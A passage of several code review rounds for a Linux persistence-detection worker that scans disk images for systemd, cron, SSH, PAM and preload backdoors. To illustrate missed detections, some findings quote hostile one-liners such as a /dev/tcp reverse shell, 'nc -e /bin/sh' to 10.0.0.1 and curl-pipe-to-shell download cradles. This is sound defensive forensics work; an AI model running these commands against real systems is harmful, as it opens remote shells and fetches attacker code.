   - **Problem:** The `.conf` branch matches any `.conf` file whose first 4 KiB contain `.so`, `/lib`, or `/usr`, and it runs before the `[Unit]`/`[Service]` check. A standalone systemd override drop-in (`override.conf` with `[Service]\nExecStart=/usr/bin/python3 /tmp/evil.py`) is routed to `/etc/ld.so.conf.d/override.conf` instead of systemd, so the systemd parser misses it while `_parse_ld_so_conf` flags `[Service]` and every non-`/` token as a `HIGH` `ld_so_conf_hijack` finding. The same false-positive explosion happens for any unrelated `.conf` file (such as `nginx.conf` or `99-sshd.conf`) that mentions `/usr` or `/lib`.
   - **Fix:** Run the `[Unit]`/`[Service]`, `[Desktop Entry]`, and SSH key checks before the `.conf` heuristic, and only route a `.conf` file to `/etc/ld.so.conf.d/` if every non-empty, non-comment line looks like an `ld.so.conf` entry (starts with `/` or `include `).
   - **If we skip it:** Standalone systemd `.conf` drop-ins are missed by the systemd parser and generic `.conf` files flood the report with false `HIGH` dynamic-linker findings.

## Should fix

3. **Analyst recommendations include every stock `INFO`-level OS binary** (`workers/persistence/src/utils/report_generator.py:L517-601`)
   - **What this is:** `generate_recommended_actions` builds the numbered "Recommended Next Actions for Analyst" list at the end of the Markdown report.
   - **Problem:** It loops over all findings regardless of severity. On a full Linux disk image with default `min_risk_level=None`, `analyze_systemd` emits 200 to 400 `INFO` findings for stock OS units, each with `target_binary_path` set, so the report tells the analyst to inspect `/usr/lib/systemd/systemd-journald`, `/usr/sbin/cron`, and hundreds of other standard binaries.
   - **Fix:** Skip `RiskLevel.INFO` findings in `generate_recommended_actions` unless `f.details.get("recommendation")` is explicitly set, and update any test fixture that relies on auto-generated recommendations from an `INFO` finding to use `RiskLevel.MEDIUM` or higher.
   - **If we skip it:** Real `CRITICAL` and `HIGH` remediation steps are buried in hundreds of noisy recommendations on full disk images.

Verdict: fix 1, 2, and 3 first.
Not checked: Live disk-image mounting via `BlockDevice` in a privileged Docker container, and PR #95 GitHub discussion comments (`gh` CLI is not installed in this environment).


---

# Review Round 12

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (304 passed in 3.46s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds `openrelik-worker-persistence` (`workers/persistence/`), a Celery worker (background job runner) that scans mounted Linux disk images and extracted files for eight startup and login persistence mechanisms plus cross-boundary execution (system configs running files from user home or temporary folders). It scores, deduplicates, and ranks findings with MITRE ATT&CK technique IDs (a public catalog of attacker techniques), writes `persistence_report.json`, and returns a Markdown task report. Scale judged against concurrent Celery workers scanning multi-partition Linux disk images with hundreds of systemd units and large extracted artifact sets.

## Requirements
- R1: done
- R2: done
- R3: partial: `resolve_targets` mounts disk images and maps standalone files, but keeps partition or archive wrapper folders on `original_path` (such as `p2/etc/crontab`), which causes root-anchored parsers to skip extracted files (finding 2)
- R4: done
- R5: partial: all eight Linux parsers and MITRE ATT&CK IDs are implemented, but stock Debian/Ubuntu PAM files and routine `/tmp` file maintenance in init scripts trigger false `CRITICAL` findings, and inline `sh -c` commands and userless crontabs misparse fields (findings 3, 4, 6, 7)
- R6: partial: cross-boundary correlation is implemented, but promotes non-execution `/tmp` references such as `mktemp` or log redirections to `CRITICAL` execution findings (finding 4)
- R7: done
- R8: done
- R9: partial: JSON and Markdown reports are generated, but `include_raw_content` defaults to `false` in the web UI and on `null` config values, and rendering every `INFO` baseline item in full bloats the Markdown `task_report` on full disk images (findings 1, 5)
- R10: done

## Must fix

1. **`include_raw_content` defaults to off in the web UI and when `null` is sent** (`workers/persistence/src/tasks.py:L50-55`, `workers/persistence/src/tasks.py:L96-100`)
   - **What this is:** The `include_raw_content` checkbox option controls whether raw configuration snippets appear in findings.
   - **Problem:** `TASK_METADATA` omits `"value": True` on `include_raw_content`, so Runestone (`web/runestone/src/utils/worker.ts:L30` and `workflowSpec.ts:L68-69`) serializes `"value": false` on every default UI run. Also, when a client omits `"value"`, the server (`server/src/lib/workflow_utils.py:L119`) sends `{"include_raw_content": None}`, and `bool(None)` turns into `False`.
   - **Fix:** Add `"value": True` to the `include_raw_content` entry in `TASK_METADATA`, and treat `None` as `True` when reading `task_config.get("include_raw_content")`.
   - **If we skip it:** Default runs from the OpenRelik UI strip `raw_content` from `persistence_report.json` and omit all configuration code blocks from the Markdown report.

2. **Prefixed `original_path` values from upstream extraction tasks miss most parsers** (`workers/persistence/src/utils/target_resolver.py:L41-46`)
   - **What this is:** `infer_virtual_path_for_standalone_file` maps extracted files from upstream tasks to virtual Linux paths like `/etc/crontab`.
   - **Problem:** Upstream `image_export` (`workers/extraction/src/image_export.py:L279`) prefixes multi-partition paths with the partition folder (like `p2/etc/crontab`), and `extract_archive` (`workers/extraction/src/archives.py:L188`) keeps top-level archive folders (like `triage-host01/home/alice/.bashrc`). `normalize_virtual_path` turns these into `/p2/etc/crontab` and `/triage-host01/home/alice/.bashrc`, which miss root-anchored checks in `os_detector.py`, `linux_cron.py`, `linux_shell_profiles.py`, `linux_init.py`, `linux_ld_preload.py`, and `is_system_config_path`.
   - **Fix:** When the normalized `original_path` does not already start with a Linux root directory (`/etc/`, `/home/`, `/root/`, `/var/`, `/lib/`, `/usr/`, `/opt/`, `/tmp/`, `/dev/`, `/run/`), strip any leading wrapper prefix before the earliest match of `("/etc/", "/home/", "/root/", "/var/", "/lib/", "/usr/")`.
   - **If we skip it:** Piping `Extract files from disk images` or `Extract files from archives` into `Persistence Analyzer` silently drops crontabs, shell profiles, init scripts, preloads, and cross-boundary alerts.

3. **Unmodified Debian and Ubuntu PAM configs trigger false `CRITICAL` auth-bypass findings** (`workers/persistence/src/utils/linux_pam_sudoers.py:L252-307`)
   - **What this is:** `_parse_pam_file` scans PAM (Pluggable Authentication Modules, the Linux login stack under `/etc/pam.d/`) for `pam_permit.so` rules that let anyone log in without a password.
   - **Problem:** It flags every `pam_permit.so` line in `auth` or `account` stacks. Every stock Debian and Ubuntu system has `auth [success=1 default=ignore] pam_unix.so`, then `auth requisite pam_deny.so`, then `auth required pam_permit.so` in `/etc/pam.d/common-auth` (and the same pattern in `common-account`), where failed logins stop at `requisite pam_deny.so` and never reach `pam_permit.so`.
   - **Fix:** Track per `module_type` whether the immediately preceding rule in that file was `requisite` `pam_deny.so`, and skip `PAM_PERMIT_AUTH_BYPASS` when `control == "required"` follows that guard.
   - **If we skip it:** Every clean Debian and Ubuntu disk image reports two false `CRITICAL` authentication-bypass findings at the top of the report.

4. **Non-execution `/tmp` references in init scripts and cron jobs trigger false `CRITICAL` cross-boundary findings** (`workers/persistence/src/utils/linux_cross_boundary.py:L37-42`, `workers/persistence/src/utils/linux_init.py:L56-58`)
   - **What this is:** `linux_init.py` and `linux_cross_boundary.py` scan root startup scripts and crontabs for executables running out of `/tmp`, `/var/tmp`, or `/dev/shm`.
   - **Problem:** `TMP_PATH_RE`, `QUOTED_TEMP_RE`, and `UNQUOTED_TEMP_RE` match any `/tmp/...` string anywhere on a line, even when it is not executed. On a stock Ubuntu system, `fn="$(mktemp /tmp/testwriteable.XXXXXXXXXX)"` in `/etc/init.d/x11-common` (or `0 2 * * * root /usr/local/bin/backup.sh > /tmp/backup.log` in `/etc/crontab`) becomes a `CRITICAL` finding with `Target Executable: /tmp/testwriteable.XXXXXXXXXX` or `/tmp/backup.log`.
   - **Fix:** Match temporary paths in shell and cron lines only in command-execution positions (matching `TMP_EXEC_RE` in `src/utils/linux_shell_profiles.py:L82-85`), excluding output redirections (`>`, `>>`) and file utilities (`mktemp`, `rm`, `mkdir`, `chmod`, `chown`, `mv`, `touch`, `stat`).
   - **If we skip it:** Stock `/etc/init.d/x11-common` and routine cron log redirections to `/tmp` generate false `CRITICAL` alerts and tell analysts to hash temp log files as binaries.

5. **Markdown `task_report` renders every `INFO` baseline unit in full and labels stock units "Suspicious"** (`workers/persistence/src/utils/report_generator.py:L195-218`, `workers/persistence/src/utils/report_generator.py:L763-778`)
   - **What this is:** `build_task_report` renders the Markdown report stored in Celery/Redis, PostgreSQL, and the web UI, while `write_json_report` writes the full JSON artifact to disk.
   - **Problem:** `build_task_report` renders a full subsection and raw file block for every `INFO` baseline item, and `get_finding_title` titles `INFO` items with no flags `"Suspicious Systemd Service Configuration"`, `"Suspicious Scheduled Cron Job"`, and `"Suspicious XDG Desktop Autostart Entry"`. A minimal 151-unit Ubuntu image produced 6,386 lines (207 KB) of Markdown, and a normal 700-unit Linux server image produces around 1 MB (25,000+ lines) in Redis and the browser DOM.
   - **Fix:** Return `format_category_name(finding.category)` in `get_finding_title` when `finding.risk_level == RiskLevel.INFO`, and cap `INFO` subsections rendered in `build_task_report` (for example at 25 items, noting how many additional `INFO` baseline entries are in `persistence_report.json`).
   - **If we skip it:** Full Linux disk images produce megabyte-sized Markdown payloads in Redis and PostgreSQL, slow down report rendering in the browser, and label hundreds of stock OS services "Suspicious".

## Should fix

6. **`extract_binary_and_script` sets `target_binary_path` to inline `sh -c` shell code** (`workers/persistence/src/utils/linux_systemd.py:L215-221`)
   - **What this is:** `extract_binary_and_script` pulls the executable and script path out of systemd `ExecStart=` commands.
   - **Problem:** When the binary is an interpreter like `/bin/sh`, the loop skips `-c` (or `-e` / `-r`) and picks the inline code argument as `script` whenever that code contains `/`. On stock `/lib/systemd/system/ifupdown-pre.service`, `target_binary_path` becomes `if [ "$CONFIGURE_INTERFACES" != "no" ] ...; fi`, and the report recommends hashing that shell snippet as a file path.
   - **Fix:** Stop scanning for a script path (`break`) when an interpreter flag takes inline code (`-c`, `-e`, `-r`, or combined short flags ending in `c` or `e` such as `-lc`).
   - **If we skip it:** Any systemd unit using `sh -c`, `bash -c`, or `python3 -c` with a slash in the inline script reports the raw shell command string as `Target Executable`.

7. **System crontab fallback misparses multi-word commands when no user column is present** (`workers/persistence/src/utils/linux_cron.py:L155-178`)
   - **What this is:** `_parse_system_crontab` parses `/etc/crontab`, `/etc/cron.d/*`, and standalone files named `crontab` (which `target_resolver.py:L59` maps to `/etc/crontab`).
   - **Problem:** Its userless fallback only triggers when `len(parts) == 6` (or `len(parts) == 2` for `@reboot`), which only works for single-word commands. A standalone `crontab -l` dump containing `*/5 * * * * /usr/bin/python3 /tmp/beacon.py` has 7 tokens, so `user` becomes `"/usr/bin/python3"` and `command` loses the interpreter.
   - **Fix:** Validate the candidate user token (`parts[1]` for `@` lines, `parts[5]` otherwise) against POSIX username syntax (`^[a-zA-Z_][a-zA-Z0-9_.-]*\$?$`); if it does not match, set `user = "root"` and keep the token at the start of `command`.
   - **If we skip it:** Standalone `crontab` files from `crontab -l` with multi-word commands report paths like `/usr/bin/python3` as `Target User` and drop the first command token.

8. **`COMMAND_IN_USER_HOME` is `CRITICAL` in `linux_ssh.py` but `HIGH` in `scoring_engine.py`** (`workers/persistence/src/utils/scoring_engine.py:L25-70`)
   - **What this is:** `scoring_engine.py` maps finding flags to `CRITICAL`, `HIGH`, `MEDIUM`, and `INFO` severity levels.
   - **Problem:** `linux_ssh.py:L453-455` flags `AuthorizedKeysCommand /home/user/script.sh` in `sshd_config` with `COMMAND_IN_USER_HOME` and `RiskLevel.CRITICAL`, because `sshd` runs that user-owned path during login. `scoring_engine.py:L69` places `COMMAND_IN_USER_HOME` in `HIGH_FLAGS` (unlike `COMMAND_IN_TMP` in `CRITICAL_FLAGS`), so `evaluate_risk_level` scores it `HIGH` unless `finding.risk_level` was already preset to `CRITICAL`.
   - **Fix:** Move `"COMMAND_IN_USER_HOME"` from `HIGH_FLAGS` to `CRITICAL_FLAGS` in `src/utils/scoring_engine.py` and add a test case in `tests/test_scoring_engine.py`.
   - **If we skip it:** Calling `evaluate_risk_level` on an unscored `COMMAND_IN_USER_HOME` finding downgrades a root-to-user privilege boundary violation to `HIGH`.

9. **Redundant defensive type checks and duplicate pass-through wrappers across `src/utils/`** (`workers/persistence/src/utils/linux_analyzer.py:L63-77`, `workers/persistence/src/utils/report_generator.py:L385-389`, `workers/persistence/src/utils/report_generator.py:L628-638`, `workers/persistence/src/utils/linux_shell_profiles.py:L118-120`, `workers/persistence/src/utils/linux_shell_profiles.py:L152-168`, `workers/persistence/src/utils/linux_systemd.py:L226-228`, `workers/persistence/src/utils/linux_ld_preload.py:L22-24`, `workers/persistence/src/utils/linux_pam_sudoers.py:L60-62`)
   - **What this is:** Helper functions and defensive runtime type guards across the analyzer, parsers, and report generator.
   - **Problem:** `_get_risk_score` in `linux_analyzer.py` handles strings and invalid values right after `score_and_rank_findings` has already converted every `finding.risk_level` to `RiskLevel`. `report_generator.py` repeats `isinstance(f.risk_level, RiskLevel)` six times and `hasattr(..., "to_dict")` twice on typed dataclasses, and four parsers define one-line wrappers (`extract_and_decode_base64`, `is_hidden_path`, `_is_hidden_path`) or re-implement `extract_user_from_path` from `linux_heuristics.py`.
   - **Fix:** Use `LEVEL_SCORE[f.risk_level]` directly in `linux_analyzer.py`, rely on `Finding.risk_level: RiskLevel` and `.to_dict()` in `report_generator.py`, and call `decode_inline_base64`, `has_hidden_path`, and `extract_user_from_path` from `linux_heuristics.py` directly.
   - **If we skip it:** Roughly 75 lines of duplicate wrappers and unreachable branches stay in `src/utils/` and require dedicated gap tests to keep coverage high.

## Nice to have

10. **Unencoded download cradles in systemd units do not set `DOWNLOAD_CRADLE`** (`workers/persistence/src/utils/linux_systemd.py:L345-356`)
    - **What this is:** `_check_suspicious_indicators` inspects systemd `Exec*` commands for threat flags.
    - **Problem:** It runs `has_download_cradle` only on decoded base64 payloads (`dec`), not on raw `cmd` (unlike `linux_cron.py`, `linux_shell_profiles.py`, `linux_init.py`, and `linux_autostart.py`). A unit with `ExecStart=/bin/sh -c "curl -fsSL http://10.0.0.1/x.sh | sh"` gets `SUSPICIOUS_SHELL_EXECUTION` (`HIGH`) without `DOWNLOAD_CRADLE`.
    - **Fix:** Add `if has_download_cradle(cmd): flags.append("DOWNLOAD_CRADLE")` in `_check_suspicious_indicators`.
    - **If we skip it:** Unencoded `curl | sh` systemd services still score `HIGH`, but lack the `DOWNLOAD_CRADLE` flag emitted by the other parsers.

Verdict: fix 1, 2, 3, 4, 5, 6, 7, 8, and 9 first.
Lean: -75 lines possible.
Not checked: Live privileged container disk-image mounts via `BlockDevice` (`losetup`/`qemu-nbd`/`ewfmount`), rebasing `code/persistence-worker` onto current `main` (221 commits behind), and PR #95 GitHub discussion comments (`gh` CLI not installed).


---

# Review Round 13

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (312 passed in 3.55s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker to scan Linux disk images (mounted read-only via `BlockDevice`) and extracted files for persistence mechanisms across systemd, cron, shell profiles, SSH, SysV init, dynamic linker preload, PAM/sudoers, and XDG autostart. It correlates cross-boundary execution from system configs into user homes or temporary directories, scores and deduplicates findings, and outputs both `persistence_report.json` and a Markdown task report (reviewed assuming concurrent Celery workers scanning multi-partition Linux server images with ~1,000 stock units and large user trees).

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Benign `/tmp` redirects and cleanup commands in system cron and systemd trigger `CRITICAL` findings** (`workers/persistence/src/utils/linux_cron.py:L36,L442`, `workers/persistence/src/utils/linux_systemd.py:L303-308`, `workers/persistence/src/utils/scoring_engine.py:L162-170`)
   - **What this is:** The cron and systemd parsers set `EXEC_FROM_TMP_OR_DEV_SHM` when a job runs code from a temporary directory, and `scoring_engine.py` escalates that flag to `CRITICAL` on system units and system crontabs.
   - **Problem:** `linux_cron.py` matches any `/(?:tmp|var/tmp|dev/shm)(?:/|\b)` substring and `linux_systemd.py` checks `any(prefix in cmd for prefix in TMP_DEV_SHM_PREFIXES)` instead of calling `extract_executed_temp_path`. Running `run_linux_persistence_analysis` on `0 2 * * * root /usr/local/bin/backup.sh > /tmp/backup.log 2>&1`, `0 3 * * * root /usr/bin/find /tmp -type f -delete`, or `ExecStartPre=/bin/rm -f /tmp/app.sock` produces a false `CRITICAL` finding.
   - **Fix:** Call `extract_executed_temp_path` from `src.utils.linux_heuristics` in `linux_cron.py` (checking `command`, `script_body`, `symlink_target`, and `decoded_payload`), `linux_systemd.py`, and `linux_autostart.py:L275,L316`, and delete `TMP_DEV_SHM_REGEX` and `TMP_DEV_SHM_PATTERN`.
   - **If we skip it:** Stock Linux images with routine `/tmp` log redirects, socket cleanup, or housekeeping cron jobs put false `CRITICAL` alerts at the top of the analyst report.

2. **Relative symlinks inside symlinked directories resolve against the wrong parent** (`workers/persistence/src/utils/models.py:L297-312`)
   - **What this is:** `safe_resolve_symlink` resolves a symbolic link (a file pointing to another path) inside a mounted image and returns its virtual target path.
   - **Problem:** It resolves `parent_real` through directory symlinks, reads the link at `os.path.join(parent_real, leaf)`, and then resolves relative `..` segments against the unresolved `parent_vdir`. On RHEL and Fedora images where `/etc/rc2.d` is a symlink to `rc.d/rc2.d`, a valid link `/etc/rc.d/rc2.d/S99evil -> ../../../opt/evil.sh` traverses above `/` when evaluated against `/etc/rc2.d` and returns `None`, and `linux_init.py:L253-257` then skips `/etc/rc.d/rc2.d/S99evil` because its physical target was already marked seen.
   - **Fix:** Compute the real parent's virtual path from `os.path.relpath(parent_real, os.path.realpath(os.path.abspath(root_path)))` and pass that path to `_resolve_virtual_symlink_target`.
   - **If we skip it:** Malicious SysV runlevel symlinks on RHEL, CentOS, and Fedora disk images can resolve to the wrong target path or be dropped completely.

3. **Earlier `ExecStop=` and `ExecReload=` directives in systemd units are ignored** (`workers/persistence/src/utils/linux_systemd.py:L157-170,L474-493`)
   - **What this is:** `analyze_unit_file` gathers command lines from `[Service]` directives to inspect them for reverse shells, encoded payloads, and suspicious paths.
   - **Problem:** Systemd permits multiple `ExecStop=` and `ExecReload=` lines and runs all of them in sequence, yet `analyze_unit_file` only keeps `_get_last` for both. A service with `ExecStop=/bin/sh -c "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"` above `ExecStop=/usr/sbin/nginx -s quit` drops the first line and scores `INFO`.
   - **Fix:** Use `_get_all` for `ExecStop` and `ExecReload` (matching `ExecStartPre` and `ExecStartPost`), extend `all_execs` with all entries, and delete the unused `_get_last` helper.
   - **If we skip it:** Persistence commands inserted before a normal stop or reload command in a systemd unit go unscanned.

## Should fix

4. **Duplicated risk-scoring ladders across all eight parsers disagree with `scoring_engine.py`** (`workers/persistence/src/utils/scoring_engine.py:L38,L58,L76,L128-220`, `workers/persistence/src/utils/linux_*.py`)
   - **What this is:** Every parser computes `finding.risk_level` with its own `if/elif` block (~140 lines across eight modules), and `score_and_rank_findings` recalculates `finding.risk_level` with `evaluate_risk_level`.
   - **Problem:** The two copies disagree in four places: `scoring_engine.py:L76` lists `USER_SYSTEMD_UNIT` in `MEDIUM_FLAGS`, promoting every non-lingering desktop user unit to `MEDIUM` and undoing the `/var/lib/systemd/linger/*` check in `linux_systemd.py:L431-433`; `linux_systemd.py:L421-430` omits `DOWNLOAD_CRADLE` (scoring `ExecStart=/usr/bin/fetch http://10.0.0.1/a | /bin/ash` as `INFO` in `analyze_systemd`); `linux_ssh.py:L448` scores `SSHD_AUTHORIZED_KEYS_COMMAND` as `MEDIUM` while `scoring_engine.py:L58` promotes it to `HIGH`; and `linux_ld_preload.py:L119` scores `/lib/evil.so` in `/etc/ld.so.preload` as `HIGH` while `scoring_engine.py:L38` promotes it to `CRITICAL`.
   - **Fix:** Keep one severity table in `scoring_engine.evaluate_risk_level` (removing `USER_SYSTEMD_UNIT` from `MEDIUM_FLAGS` so `USER_LINGER_ENABLED` controls `INFO` vs `MEDIUM`, and aligning the remaining flags), call `evaluate_risk_level` from the parsers, and delete the eight duplicate risk blocks.
   - **If we skip it:** Desktop Linux images emit `MEDIUM` findings for every benign user systemd unit, and individual parsers return different severities than `run_linux_persistence_analysis`.

## Nice to have

5. **Unused package re-exports in `src/utils/__init__.py`** (`workers/persistence/src/utils/__init__.py:L18-78`)
   - **What this is:** `src/utils/__init__.py` imports and re-exports 24 symbols from six submodules.
   - **Problem:** Every caller in `src/` and `tests/` imports directly from `src.utils.<submodule>`, so importing any single utility submodule eagerly loads every parser and `openrelik_worker_common.reporting`.
   - **Fix:** Trim `src/utils/__init__.py` to the license header and docstring, matching `src/__init__.py`.
   - **If we skip it:** Any import under `src.utils` pulls in the whole analyzer graph and keeps 60 lines of unused re-export code.

Verdict: fix 1, 2, 3, and 4 first.
Lean: -200 lines possible.
Not checked: Live Docker image build and privileged `BlockDevice` mounting on the dev stack, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 14

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (316 passed in 3.54s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker (`workers/persistence/`) to scan mounted Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, `ld.so.preload`, PAM/sudoers, and XDG autostart). It correlates privilege-boundary violations where root/system configs execute files in user homes or temp directories, scores and deduplicates findings, and outputs `persistence_report.json` alongside an OpenRelik Markdown task report. Scale was judged assuming concurrent Celery workers mounting multi-partition Linux disk images and processing multi-file extraction batches from `image_export` and `extract_archive`.

## Requirements
- R1: done
- R2: done
- R3: missing: archive-extracted files whose `original_path` has no Linux root prefix (such as `"crontab"` or `"triage_bundle/crontab"` from `extract_archive`) return early before filename and content heuristics run
- R4: done
- R5: missing: userless `crontab` files lose `PATH`-resolved command names to the `user` field; cron and systemd parsers drop or under-score symlinks to user homes and absent `tmpfs` targets; custom `AuthorizedKeysFile` misassigns `%u` directory users and skips relative paths
- R6: missing: `linux_cross_boundary.py` ignores `symlink_target` on cron/init findings (leaving `/etc/rc3.d/S99tmp -> ../../tmp/persist.sh` at `HIGH` and `sysv_init_script`) and matches `"/rc"` broadly enough to misclassify `/etc/profile.d/rc*` scripts as `cross_boundary_init`
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Archive-extracted files skip filename and content routing** (`workers/persistence/src/utils/target_resolver.py:L41-68`)
   - **What this is:** `infer_virtual_path_for_standalone_file` maps loose or extracted input files to virtual Linux paths like `/etc/crontab` so the parsers know which file they are looking at.
   - **Problem:** OpenRelik's `extract_archive` worker (`workers/extraction/src/archives.py:L188`) always sets `original_path` to the archive-relative path, such as `"crontab"` or `"triage_bundle/.bashrc"`. Because `orig_path` is non-empty, line 67 returns `"/crontab"` or `"/triage_bundle/.bashrc"` immediately and skips all filename and content heuristics, producing zero findings.
   - **Fix:** Return early inside `if orig_path:` only when `norm_orig.startswith(root_dirs)` or `strip_anchors` matched; otherwise fall through to the filename and content heuristics and use `norm_orig` as the final fallback on line 152.
   - **If we skip it:** Piping `extract_archive` into the persistence worker on flat or folder-wrapped triage archives silently misses `CRITICAL` persistence files (`crontab`, `.bashrc`, `rc.local`, `ld.so.preload`).

2. **Userless `crontab` lines eat the command binary as the username** (`workers/persistence/src/utils/linux_cron.py:L157-179`)
   - **What this is:** `_parse_system_crontab` parses `/etc/crontab`, `/etc/cron.d/*`, and standalone files named `crontab` (mapped to `/etc/crontab` by `target_resolver.py:L81`).
   - **Problem:** When a userless `crontab` dump (`crontab -l > crontab`) runs a tool by name via `PATH` rather than an absolute path, such as `0 * * * * nc -e /bin/sh 10.0.0.1 4444` or `0 * * * * curl -fsSL http://10.0.0.1/p.sh | sh`, `POSIX_USER_REGEX` matches `"nc"` or `"curl"` as `user` and strips it from `command`. `_build_finding` only scans the stripped `command`, so both the `CRITICAL` reverse shell and `HIGH` download cradle drop to `INFO`.
   - **Fix:** Treat the post-schedule token as part of `command` (with `user = "root"`) when the following token starts with `"-"` or the token is a known command/interpreter (`sh`, `bash`, `curl`, `wget`, `nc`, `ncat`, `netcat`, `socat`, `python`, `python3`, `perl`, `php`, `ruby`, `echo`, `printf`, `eval`, `exec`, `nohup`, `env`, `mkfifo`).
   - **If we skip it:** Reverse shells and download cradles in standalone `crontab` dumps are misreported as `INFO` jobs owned by users named `nc` or `curl`, and disappear when `min_risk_level` is set above `INFO`.

3. **Cross-boundary correlation misses `symlink_target` and mislabels `/etc/*/rc*` configs** (`workers/persistence/src/utils/linux_cross_boundary.py:L148-178, L255-316`)
   - **What this is:** `analyze_cross_boundary` promotes system-level configs that run files in `/home/<user>/*` or temp directories (`/tmp`, `/var/tmp`, `/dev/shm`) to `cross_boundary_*` findings with `CRITICAL` severity.
   - **Problem:** `_search_finding_for_user_home` and `_search_finding_for_temp_path` never inspect `finding.details["symlink_target"]`, so `/etc/rc3.d/S99tmp -> ../../tmp/persist.sh` stays `HIGH` (`sysv_init_script`) instead of `CRITICAL` (`cross_boundary_init`). In `_detect_config_type`, `"/rc" in norm_path` runs before shell/sudoers/PAM/autostart checks, mislabeling `/etc/profile.d/rc-env.sh` as `cross_boundary_init` while `/etc/profile.d/99-custom.sh` becomes `cross_boundary_shell_rc_injection` (rendered as `"Cross Boundary Shell Rc Injection"` in the report).
   - **Fix:** Add `"symlink_target"` to the detail keys checked in `_search_finding_for_user_home` and `_search_finding_for_temp_path`; check `cat_lower` / explicit `rc.local` and `rc[0-6s].d` paths instead of `"/rc" in norm_path`; and add `cross_boundary_shell` to `_detect_config_type` and `report_generator.py`.
   - **If we skip it:** Runlevel symlinks into `/tmp` miss `CRITICAL` escalation (breaking R6), and global shell profile findings get misleading init-script or raw snake-case titles in the report.

4. **Systemd and periodic cron parsers miss symlinks to user homes and absent `tmpfs` targets** (`workers/persistence/src/utils/linux_cron.py:L329-358`, `workers/persistence/src/utils/linux_systemd.py:L412-475`)
   - **What this is:** `_parse_cron_script` inspects `/etc/cron.{hourly,daily,weekly,monthly}/*`, and `analyze_unit_file` inspects systemd units under `/etc/systemd/system/*`.
   - **Problem:** On a forensic disk image, `/dev/shm` is an in-memory `tmpfs` filesystem (never written to disk) and `/tmp` is often `tmpfs` or cleared on shutdown. `_parse_cron_script` returns `[]` when `target.read_text(virtual_path)` is `None` before checking `target.resolve_symlink(virtual_path)`, dropping `/etc/cron.hourly/job -> /dev/shm/payload.sh`; `analyze_unit_file` never calls `target.resolve_symlink(path)`, so `/etc/systemd/system/shm.service -> /dev/shm/shm.service` emits nothing and `systemctl enable /home/alice/helper.service` (`/etc/systemd/system/helper.service -> /home/alice/helper.service` running `/usr/bin/id`) scores `INFO` even though `alice` owns a root-executed unit file.
   - **Fix:** Check `target.resolve_symlink(...)` before returning on unreadable files in both parsers (ignoring `/dev/null`, which systemd uses to mask disabled units), and flag symlinks from system unit or cron directories into `/home/*` or temp paths.
   - **If we skip it:** System cron and systemd persistence backed by `/dev/shm` or `systemctl enable /home/<user>/...` produces either zero findings or an `INFO` baseline result.

5. **Custom `AuthorizedKeysFile` misassigns `%u` directory users and misses relative paths** (`workers/persistence/src/utils/linux_ssh.py:L562-593`)
   - **What this is:** `_resolve_custom_pattern` expands non-standard `AuthorizedKeysFile` paths from `sshd_config` (where `%u` is the username and `%h` is the user's home directory) and scans the matching key files.
   - **Problem:** For `AuthorizedKeysFile /etc/ssh/keys/%u/authorized_keys`, `posixpath.basename(vpath)` sets `user = "authorized_keys"` instead of `"root"` on `/etc/ssh/keys/root/authorized_keys`, missing `ROOT_AUTHORIZED_KEY` (`MEDIUM`) and root cross-boundary checks (`CRITICAL`). For relative paths like `AuthorizedKeysFile .hidden_keys` (which OpenSSH resolves inside each user's home directory), the `else` branch only checks `/.hidden_keys` at the filesystem root and misses `/home/alice/.hidden_keys` and `/root/.hidden_keys`.
   - **Fix:** Prepend `"%h/"` to relative `AuthorizedKeysFile` tokens (those not starting with `"/"`, `"%h"`, or `"~"`), and extract `user` from the path segment matching `%u` instead of `posixpath.basename(vpath)`.
   - **If we skip it:** Persistence keys hidden via relative `AuthorizedKeysFile` paths are missed completely, and root keys stored under `/etc/ssh/keys/%u/authorized_keys` lose root severity scoring.

## Should fix

6. **Dead wrapper functions and unreachable category/flag branches** (`workers/persistence/src/utils/models.py:L226-249`, `workers/persistence/src/utils/os_detector.py:L85-95`, `workers/persistence/src/utils/scoring_engine.py:L157, L193-198`, `workers/persistence/src/utils/report_generator.py:L35, L172, L192, L210, L214, L216, L299, L305, L769-781`)
   - **What this is:** Helper wrappers (`safe_read_text`, `build_analysis_context`, `render_markdown_report`) and fallback branches in `scoring_engine.py` and `report_generator.py`.
   - **Problem:** None of those three functions are called anywhere in `src/` (only unit tests call them). In addition, `scoring_engine.py` and `report_generator.py` check legacy category and flag names that no parser ever emits (`"user_systemd"`, `"user_systemd_unit"`, `"user_xdg_autostart"`, `"rc_local"`, `"ld_preload"`, `"ld_so_preload"`, `"sudoers"`, `"pam_module"`, `"cross_boundary_persistence"`, `"CRON_DOWNLOAD_AND_EXECUTE"`, `"LD_PRELOAD_FILE_PRESENT"`, `"SUDOERS_NOPASSWD_ALL"`).
   - **Fix:** Delete the three unused wrapper functions (updating tests to call `target.read_text`, `detect_os_and_hostname`, and `build_task_report(...).to_markdown()`) and remove the unreachable category/flag branches (~70 lines).
   - **If we skip it:** Readers and tests maintain 70 lines of dead code and stale flag/category names that mask real category mismatches.

